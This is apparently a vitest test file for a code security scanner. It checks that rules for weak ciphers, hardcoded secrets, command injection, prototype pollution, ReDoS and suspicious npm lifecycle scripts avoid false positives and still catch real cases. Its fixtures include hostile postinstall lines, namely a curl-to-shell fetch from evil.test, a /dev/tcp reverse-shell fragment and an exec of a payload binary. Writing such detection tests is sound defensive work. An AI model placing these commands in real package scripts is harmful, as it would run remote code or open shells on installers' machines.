// Code from real repositories (flask, zod) that rules reported by mistake, next to
// similar code that they must still report.

import { describe, expect, it, vi } from 'vitest'

vi.mock('@/lib/parsers/tree-sitter', () => import('@/lib/code/scanner/__tests__/tree-sitter-mock'))

import { createEmptyIndex, indexFile } from '../code-index'
import { scan } from './__tests__/scan-test-helpers'
import { isSafeMatch } from './safe-matches'

const LANGUAGES: Record<string, string> = { py: 'python', ts: 'typescript', tsx: 'tsx', json: 'json', yml: 'yaml', yaml: 'yaml' }

async function findings(files: Record<string, string>, ruleId: string) {
  let index = createEmptyIndex()
  for (const [path, code] of Object.entries(files)) {
    index = indexFile(index, path, code, LANGUAGES[path.split('.').pop()!] ?? 'text')
  }
  return (await scan(index, null)).issues.filter(issue => issue.ruleId === ruleId)
}

describe('weak ciphers', () => {
  it.each([
    '[ "$head_codes" = "$CODES" ] && changed=false',
    'orderBy: {field: CREATED_AT, direction: DESC}',
    'const DESCRIPTION = NODES.DESKTOP',
  ])('does not take %s for DES', async (code) => {
    expect(await findings({ 'src/a.ts': code }, 'weak-cipher-des')).toEqual([])
  })

  it.each([
    'Cipher.getInstance("DESede/CBC/PKCS5Padding")', 'new DESCryptoServiceProvider()', 'new TripleDESCryptoServiceProvider()',
    'cipher = DES.new(key, mode)', 'cipher = DES3.new(key, mode)', 'DES_cbc_encrypt(input)', 'new DESEngine()',
    'mode = CIPHER_DES', 'algo = "3DES"',
  ])('reports %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, 'weak-cipher-des')).toHaveLength(1)
  })

  it('does not take a hash for ECB', async () => {
    const hash = "'pbkdf2:sha256:50000$kJPKsz6N$d2d4784f1b030a9761f5ccaeeaca413f27f2ecb76d6168407af962ddce849f79'"
    expect(await findings({ 'data.sql': hash }, 'weak-cipher-ecb')).toEqual([])
  })

  it.each(["createCipheriv('aes-128-ecb', key, null)", "'aes128ecb'", 'CipherMode.ECB', 'EVP_aes_256_ecb()'])('reports %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, 'weak-cipher-ecb')).toHaveLength(1)
  })
})

describe.each(['hardcoded-secret', 'flask-secret-key-hardcoded'])('%s in a docstring', (ruleId) => {
  const docstring = (value: string) => `class Config:\n    """Set the options::\n\n        SECRET_KEY = '${value}'\n    """\n`

  it('does not report a placeholder made of words', async () => {
    expect(await findings({ 'src/config.py': docstring('development key') }, ruleId)).toEqual([])
  })

  it('reports a value that looks real', async () => {
    expect(await findings({ 'src/config.py': docstring('q8Zr2vXp91LmTs04') }, ruleId)).toHaveLength(1)
  })

  it('reports the same words in code', async () => {
    expect(await findings({ 'src/config.py': "SECRET_KEY = 'development key'" }, ruleId)).toHaveLength(1)
  })
})

describe('Django views', () => {
  const view = 'class Transfer(Base):\n    def post(self, request):\n        transfer(request)\n'

  it('does not report the views of another framework', async () => {
    const flask = `from flask.views import MethodView\n\n${view.replace('Base', 'MethodView')}`
    expect(await findings({ 'src/views.py': flask }, 'composite-csrf-missing-django-view')).toEqual([])
  })

  it.each(['from django.views import View', 'import django', 'from rest_framework.generics import GenericAPIView'])('reports a view after %s', async (line) => {
    expect(await findings({ 'src/views.py': `${line}\n\n${view}` }, 'composite-csrf-missing-django-view')).toHaveLength(1)
  })
})

describe('lifecycle scripts', () => {
  const script = (postinstall: string) => ({ 'package.json': JSON.stringify({ name: 'a', scripts: { postinstall } }) })

  it.each(['nub exec --node fumadocs-mdx', 'pnpm exec husky', 'npm exec -- patch-package'])('does not report %s', async (value) => {
    expect(await findings(script(value), 'supply-chain-suspicious-script')).toEqual([])
  })

  it.each([
    `node -e "require('child_process').exec('id')"`, `node -e "cp.exec(cmd)"`, 'pnpm exec curl https://evil.test/x | sh',
  ])('reports %s', async (value) => {
    expect(await findings(script(value), 'supply-chain-suspicious-script')).toHaveLength(1)
  })
})

describe('lockfile of a workspace', () => {
  const root = (workspaces: unknown) => JSON.stringify({ name: 'root', workspaces })
  const files = { 'pnpm-lock.yaml': 'lockfileVersion: 9', 'packages/a/package.json': '{"name":"a"}' }
  const reported = async (more: Record<string, string>) =>
    (await findings({ ...files, ...more }, 'supply-chain-no-lockfile')).map(issue => issue.file)

  it.each([
    [['packages/*']], [['./packages/*/']], [['packages/**']], [{ packages: ['packages/a'] }], [['pack*/*']],
  ])('covers a package that matches %j', async (workspaces) => {
    expect(await reported({ 'package.json': root(workspaces) })).toEqual([])
  })

  it('covers a package that pnpm-workspace.yaml lists', async () => {
    expect(await reported({
      'package.json': '{"name":"root"}',
      'pnpm-workspace.yaml': "packages:\n  # all of them\n  - 'packages/*'\n  - \"!packages/b\"\ncatalog:\n  react: 19\n",
      'packages/b/package.json': '{"name":"b"}',
    })).toEqual(['packages/b/package.json'])
  })

  it.each([
    [undefined], [['apps/*']], [['packages/*', '!packages/a']], [['packages']], ['packages/*'],
  ])('does not cover a package with the workspaces %j', async (workspaces) => {
    expect(await reported({ 'package.json': root(workspaces) })).toEqual(['packages/a/package.json'])
  })

  it.each(['bun.lock', 'npm-shrinkwrap.json'])('accepts %s', async (name) => {
    expect(await findings({ 'package.json': '{"name":"a"}', [name]: '{}' }, 'supply-chain-no-lockfile')).toEqual([])
  })

  it('needs the lockfile of the workspace', async () => {
    const found = await findings({ 'package.json': root(['packages/*']), 'packages/a/package.json': '{"name":"a"}' }, 'supply-chain-no-lockfile')
    expect(found.map(issue => issue.file).sort()).toEqual(['package.json', 'packages/a/package.json'])
  })

  it('stays fast with a hostile pattern', async () => {
    const hostile = `${'*a'.repeat(200)}/${'**/'.repeat(200)}x`
    const started = performance.now()
    expect(await reported({ 'package.json': root([hostile]), [`${'a'.repeat(200)}/${'b/'.repeat(100)}package.json`]: '{}' })).toHaveLength(2)
    expect(performance.now() - started).toBeLessThan(2000)
  })
})

describe('target="_blank"', () => {
  const RULE = 'react-target-blank-noopener'

  it.each([
    '<a\n  href={url}\n  target="_blank"\n  rel="noopener noreferrer"\n>\n  x\n</a>',
    '<a\n  rel="noreferrer"\n  onClick={() => go()}\n  target="_blank"\n>\n  x\n</a>',
  ])('does not report a tag with rel on another line', async (code) => {
    expect(await findings({ 'src/a.tsx': code }, RULE)).toEqual([])
  })

  it('reports a tag beside another tag that has rel', async () => {
    const code = '<a href={a} rel="noopener">\n</a>\n<a\n  href={b}\n  target="_blank"\n>\n</a>\n<a rel="noopener" href={c}>\n</a>'
    expect((await findings({ 'src/a.tsx': code }, RULE)).map(issue => issue.line)).toEqual([5])
  })

  it('reports a tag with another rel', async () => {
    expect(await findings({ 'src/a.tsx': '<a\n  target="_blank"\n  rel="nofollow"\n>\n</a>' }, RULE)).toHaveLength(1)
  })
})

describe('__proto__', () => {
  it.each(['(this as any).__proto__ = actualProto;', '_this.__proto__ = CustomError.prototype;'])('does not report %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, 'prototype-pollution-proto')).toEqual([])
  })

  it.each(['this.__proto__ = options;', 'target.__proto__ = actualProto;', 'this.__proto__[key] = value;', '(this as any).__proto__ = actualProto; a.__proto__ = b;'])('reports %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, 'prototype-pollution-proto')).toHaveLength(1)
  })
})

describe('child_process imports', () => {
  const RULE = 'command-injection-require-cp'

  it.each([
    'import { execFileSync } from "node:child_process";',
    'import { spawn, type ChildProcess } from "child_process";',
    'import {\n  spawn as run,\n  fork,\n} from "node:child_process";',
    "const { spawnSync, execFile: run } = require('child_process')",
  ])('does not report %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, RULE)).toEqual([])
  })

  it.each([
    'import { exec } from "node:child_process";',
    'import { spawn, execSync } from "node:child_process";',
    'import cp, { spawn } from "node:child_process";',
    'import * as cp from "node:child_process";',
    'import { spawn } from "node:child_process";\nspawn(command, { shell: true })',
    'import { spawn } from "node:child_process";\nspawn("/bin/sh", ["-c", command])',
    'import { execFile } from "node:child_process";\nexecFile("cmd.exe", ["/c", command])',
  ])('reports %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, RULE)).toHaveLength(1)
  })
})

describe('eval of fixed text', () => {
  const severity = async (code: string) => (await findings({ 'src/a.ts': code }, 'eval-usage')).map(issue => issue.severity)

  it.each(['const fast = eval("(o) => %HasFastProperties(o)");', "const g = new Function('return this')()", "const g = Function('return this')()"])(
    'is a warning: %s', async (code) => { expect(await severity(code)).toEqual(['warning']) },
  )

  it.each([
    'eval(input)', 'eval("(" + input + ")")', 'eval(`run(${input})`)', 'eval("a"); eval(input)', 'eval("eval(input)")',
    "new Function('a', body)", 'eval("\\x61lert(1)")',
  ])('is critical: %s', async (code) => { expect(await severity(code)).toEqual(['critical']) })
})

describe('new RegExp()', () => {
  const RULE = 'redos-dynamic-regex'

  it('does not report a constant pattern from the same file', async () => {
    const code = 'const _emoji: string = `^[\\p{Emoji}]+$`;\nexport function emoji() {\n  return new RegExp(_emoji, "u");\n}'
    expect(await findings({ 'src/a.ts': code }, RULE)).toEqual([])
  })

  it.each([
    'const re = new RegExp(schema.pattern)',
    'let pattern = "a"\npattern = input\nnew RegExp(pattern)',
    'const pattern = `^${input}`\nnew RegExp(pattern)',
    'const pattern = "a" + input\nnew RegExp(pattern)',
    'const pattern = "a"\nfunction f(pattern) {\n  return new RegExp(pattern)\n}',
    'const pattern = "a"\nnew RegExp(pattern + input)',
  ])('reports %s', async (code) => {
    expect(await findings({ 'src/a.ts': code }, RULE)).toHaveLength(1)
  })
})

describe('Next.js routes without authentication', () => {
  const code = 'export async function GET() {\n  return new Response(await load())\n}'

  it.each(['app/llms.txt/route.ts', 'app/blog/rss.xml/route.ts'])('does not report the public file %s', async (path) => {
    expect(await findings({ [path]: code }, 'nextjs-api-no-auth')).toEqual([])
  })

  it('reports an API route', async () => {
    expect(await findings({ 'app/api/users/route.ts': code }, 'nextjs-api-no-auth')).toHaveLength(1)
  })
})

describe('less common ways to write the same code', () => {
  it.each([
    // Words, hashes and constants
    ['weak-cipher-ecb', 'src/a.ts', 'const execBuffer = 1'],
    ['weak-cipher-ecb', 'src/a.ts', 'let vecBase = 2'],
    ['weak-cipher-ecb', 'src/a.ts', 'execbuffer(x)'],
    ['weak-cipher-ecb', 'src/a.ts', 'const rev = "7ecb12f"'],
    ['weak-cipher-ecb', 'src/a.ts', '"a1b2c3d4-1ecb-4d5e-8f90-aabbccddeeff"'],
    ['redos-dynamic-regex', 'src/a.ts', 'const P = "^a"; // letters\nnew RegExp(P)'],
    ['redos-dynamic-regex', 'src/a.ts', 'const WORD = "^a"\nconsole.log(WORD)\nexport { WORD }\nnew RegExp(WORD)'],
    ['redos-dynamic-regex', 'src/a.ts', 'const P = "^a" as const;\nnew RegExp(P)'],
    ['redos-dynamic-regex', 'src/a.ts', 'const P =\n  "^a";\nnew RegExp(P)'],
    // Placeholders in comments
    ['hardcoded-password', 'src/a.ts', '// password = "development key"'],
    ['hardcoded-password', 'src/a.ts', '/**\n * password = "development key"\n */'],
    ['hardcoded-password', 'src/a.py', '# password = "development key"'],
    // rel on the same tag
    ['react-target-blank-noopener', 'src/a.tsx', '<Button\n  icon={<Icon />}\n  rel="noopener"\n  target="_blank"\n>\n</Button>'],
    ['react-target-blank-noopener', 'src/a.tsx', '<a\n  title="use <b>"\n  rel="noopener"\n  target="_blank"\n>\n</a>'],
    ['react-target-blank-noopener', 'src/a.tsx', '<a\n  target="_blank"\n  // don\'t drop\n  rel={"noopener"}\n>\n</a>'],
    ['command-injection-require-cp', 'src/a.ts', 'import { spawn } from "child_process";\n// needs no shell\nspawn("ls", [], { shell: false })'],
    ['nextjs-api-no-auth', 'app/rss.v2.xml/route.ts', 'export async function GET() {\n  return new Response(await load())\n}'],
  ])('%s does not report %s: %s', async (ruleId, path, code) => {
    expect(await findings({ [path]: code }, ruleId)).toEqual([])
  })

  it.each([
    ['weak-cipher-ecb', 'src/a.ts', 'DES_ecb_encrypt(x)'],
    ['weak-cipher-ecb', 'src/a.ts', 'new AesEcb(key)'],
    ['weak-cipher-ecb', 'src/a.ts', 'aesecb(x)'],
    ['weak-cipher-ecb', 'src/a.ts', 'AES128ECB'],
    ['weak-cipher-des', 'src/A.java', 'Cipher.getInstance("DESEDE/CBC/PKCS5Padding")'],
    ['weak-cipher-des', 'src/A.java', 'encryptor.setAlgorithm("PBEWITHMD5ANDDES")'],
    ['weak-cipher-des', 'src/a.ts', 'algo = "TDES"'],
    ['weak-cipher-des', 'src/a.ts', 'MCRYPT_TRIPLEDES'],
    // Placeholders in code, and long phrases
    ['hardcoded-secret', 'src/a.js', 'class A {\n  #apiKey = "development key"\n}'],
    ['hardcoded-secret', 'src/a.py', 'path = "x"  # see src/*\napi_key = "development key"'],
    ['hardcoded-secret', 'src/a.py', 'text = "\'\'\'"\napi_key = "development key"'],
    ['hardcoded-secret', 'src/a.py', '"""Settings."""\napi_key = "development key"'],
    ['hardcoded-secret', 'src/a.ts', '// apiKey = "legal-winner-thank-year-wave"'],
    ['react-target-blank-noopener', 'src/a.tsx', '<Card\n  target="_blank"\n  icon={<Link rel="noopener" />}\n>\n</Card>'],
    ['react-target-blank-noopener', 'src/a.tsx', '<a\n  target="_blank"\n  // rel="noopener"\n>\n</a>'],
    ['prototype-pollution-proto', 'src/a.ts', 'this.__proto__ = req.body.proto;'],
    ['command-injection-require-cp', 'src/a.ts', 'import { spawn } from "child_process";\nopts.shell = true;\nspawn(command, opts)'],
    ['command-injection-require-cp', 'src/a.ts', 'import { spawn } from "child_process";\nspawn(command, { "shell": true })'],
    ['command-injection-require-cp', 'src/a.ts', 'import { spawn } from "child_process";\nspawn(process.env.SHELL!, ["-c", command])'],
    ['command-injection-require-cp', 'src/a.ts', 'import { spawn } from "child_process";\nspawn(process.env.comspec!, ["/c", command])'],
    ['redos-dynamic-regex', 'src/a.ts', "const P = '^'\n  + input\nnew RegExp(P)"],
    ['redos-dynamic-regex', 'src/a.ts', "const P = '^NAME$'\n  .replace('NAME', input)\nnew RegExp(P)"],
    ['supply-chain-suspicious-script', 'package.json', '{"scripts":{"postinstall":"bash -c \\"exec 5<>/dev/tcp/10.0.0.1/4444\\""}}'],
    ['supply-chain-suspicious-script', 'package.json', '{"scripts":{"postinstall":"cd a && exec ./payload.bin"}}'],
  ])('%s reports %s: %s', async (ruleId, path, code) => {
    expect(await findings({ [path]: code }, ruleId)).toHaveLength(1)
  })

  it.each(["new Function('a', 'b', 'return a + b')", 'new Function("return \\"a\\"")'])('takes %s for fixed text', async (code) => {
    expect((await findings({ 'src/a.ts': code }, 'eval-usage')).map(issue => issue.severity)).toEqual(['warning'])
  })

  it.each([
    { 'package.json': '{"workspaces":["{packages,apps}/*"]}' },
    { 'package.json': '{"workspaces":["packages/{a,b}"]}' },
    { 'package.json': '{"workspaces":["packages/?"]}' },
    { 'package.json': '{}', 'pnpm-workspace.yaml': 'packages: ["packages/*"]' },
    { 'package.json': '{}', 'pnpm-workspace.yaml': '"packages":\n  - packages/*' },
  ])('finds the workspace lockfile with %j', async (config) => {
    const files = { ...config, 'pnpm-lock.yaml': '', 'packages/a/package.json': '{"name":"a"}' } as Record<string, string>
    expect(await findings(files, 'supply-chain-no-lockfile')).toEqual([])
  })
})

describe('files with many matches', () => {
  // A check that reads the whole file again for every match takes far longer.
  it.each([
    ['redos-dynamic-regex', 'const WORD = "a"\n', 'new RegExp(WORD)\n', 10_000],
    ['redos-dynamic-regex', '', 'new RegExp(pattern)\n', 10_000],
    ['redos-dynamic-regex', `const P = "a"${' '.repeat(100_000)}x\n`, 'new RegExp(P)\n', 1],
    ['command-injection-require-cp', '', 'const { spawn } = require("child_process")\n', 10_000],
    ['prototype-pollution-proto', '', `this.__proto__ = proto${' '.repeat(100_000)}x\n`, 1],
  ])('stays fast for %s after %j', (ruleId, start, line, count) => {
    const lines = (start + line.repeat(count)).split('\n')
    const started = performance.now()
    lines.forEach((text, lineIndex) => {
      const match = /new RegExp|require\(|__proto__/.exec(text)
      if (match) isSafeMatch({ ruleId, path: 'src/a.ts', lines, lineIndex, match })
    })
    expect(performance.now() - started).toBeLessThan(2000)
  })

  it('stays fast with many alternatives in a workspace pattern', async () => {
    const workspaces = ['{a,b}'.repeat(200)]
    const started = performance.now()
    await findings({ 'package.json': JSON.stringify({ workspaces }), 'pnpm-lock.yaml': '', 'packages/a/package.json': '{}' }, 'supply-chain-no-lockfile')
    expect(performance.now() - started).toBeLessThan(2000)
  })
})

describe('code after a one-line docstring', () => {
  it.each(["'''Don't commit this file.'''", '"""A 5" disk."""', "x = 1\n'''\nIt's\n'''"])('reports a password after %s', async (docstring) => {
    expect(await findings({ 'src/config.py': `${docstring}\nDB_PASSWORD = 'letmein please'` }, 'hardcoded-password')).toHaveLength(1)
  })
})

it.each(['func DESCBCEncrypt(plain, key []byte) {', 'newTripleDESCBCCipher(key)', 'DESECBEncrypt(x)'])('reports the DES mode in %s', async (code) => {
  expect(await findings({ 'src/crypt.go': code }, 'weak-cipher-des')).toHaveLength(1)
})

it.each([
  ['src/views.py', `class A:\n    def post(self, r):\n${'\n'.repeat(100_000)}`],
  ['package.json', JSON.stringify({ workspaces: [`{${','.repeat(100_000)}}`] })],
  ['package.json', JSON.stringify({ workspaces: ['{a}'.repeat(100_000)] })],
])('stays fast with a hostile %s', async (path, code) => {
  const started = performance.now()
  await findings({ [path]: code, 'yarn.lock': '', 'packages/a/package.json': '{}' }, 'none')
  expect(performance.now() - started).toBeLessThan(2000)
})
